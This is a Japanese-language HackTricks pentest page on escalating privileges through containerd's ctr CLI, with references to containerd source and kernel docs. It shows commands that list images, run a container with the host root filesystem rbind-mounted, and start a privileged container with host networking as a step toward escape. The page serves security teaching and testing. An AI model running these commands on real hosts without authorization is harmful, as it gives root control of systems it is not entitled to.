# <span class="translation-source-anchor" id="containerd-ctr-privilege-escalation"></span>Containerd（ctr）の権限昇格

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="basic-information"></span>基本情報

次のリンクを参照して、**コンテナスタックにおける`containerd`と`ctr`の位置づけ**を確認してください：

{{#ref}}
container-security/runtimes-and-engines.md
{{#endref}}

## PE 1

ホストに、containerdに同梱されているネイティブCLIの`ctr`コマンドがある場合：<sup>[[1]](#references)</sup>

```bash
which ctr
/usr/bin/ctr
```

containerdが認識しているイメージを一覧表示できます：<sup>[[2]](#references)</sup>

```bash
ctr image list
REF                                  TYPE                                                 DIGEST                                                                  SIZE      PLATFORMS   LABELS
registry:5000/alpine:latest application/vnd.docker.distribution.manifest.v2+json sha256:0565dfc4f13e1df6a2ba35e8ad549b7cb8ce6bccbc472ba69e3fe9326f186fe2 100.1 MiB linux/amd64 -
registry:5000/ubuntu:latest application/vnd.docker.distribution.manifest.v2+json sha256:ea80198bccd78360e4a36eb43f386134b837455dc5ad03236d97133f3ed3571a 302.8 MiB linux/amd64 -
```

次に、**ホストのルートディレクトリをコンテナのルートディレクトリに再帰的にバインドマウントして、イメージのいずれかを実行**します：<sup>[[3]](#references)[[4]](#references)</sup>

```bash
ctr run --mount type=bind,src=/,dst=/,options=rbind -t registry:5000/ubuntu:latest ubuntu bash
```

## PE 2

コンテナを特権モードで実行し、エスケープを試みます。\
ホストネットワークを使用して特権コンテナを実行するには、次のようにします：<sup>[[5]](#references)[[6]](#references)</sup>

```bash
 ctr run --privileged --net-host -t registry:5000/modified-ubuntu:latest ubuntu bash
```

`--privileged`を指定すると、プロセスに呼び出し元の有効なLinuxケイパビリティが付与され、いくつかの分離制御が解除されます。ただし、エスケープの成否は環境に依存します。エスケープを試すには、次のページで紹介する手法を使用してください：<sup>[[5]](#references)</sup>

{{#ref}}
container-security/
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [containerd入門](https://github.com/containerd/containerd/blob/main/docs/getting-started.md)
- [2] [ctr imageコマンドの実装](https://github.com/containerd/containerd/blob/main/cmd/ctr/commands/images/images.go)
- [3] [ctr runコマンドの実装](https://github.com/containerd/containerd/blob/main/cmd/ctr/commands/run/run.go)
- [4] [Linuxカーネルの共有サブツリーに関するドキュメント](https://docs.kernel.org/filesystems/sharedsubtree.html)
- [5] [containerd OCIパッケージ：`WithPrivileged`](https://pkg.go.dev/github.com/containerd/containerd%40v1.7.33/oci)
- [6] [containerd `ctr`コマンドのフラグ](https://github.com/containerd/containerd/blob/main/cmd/ctr/commands/commands.go)

{{#include ../../banners/hacktricks-training.md}}
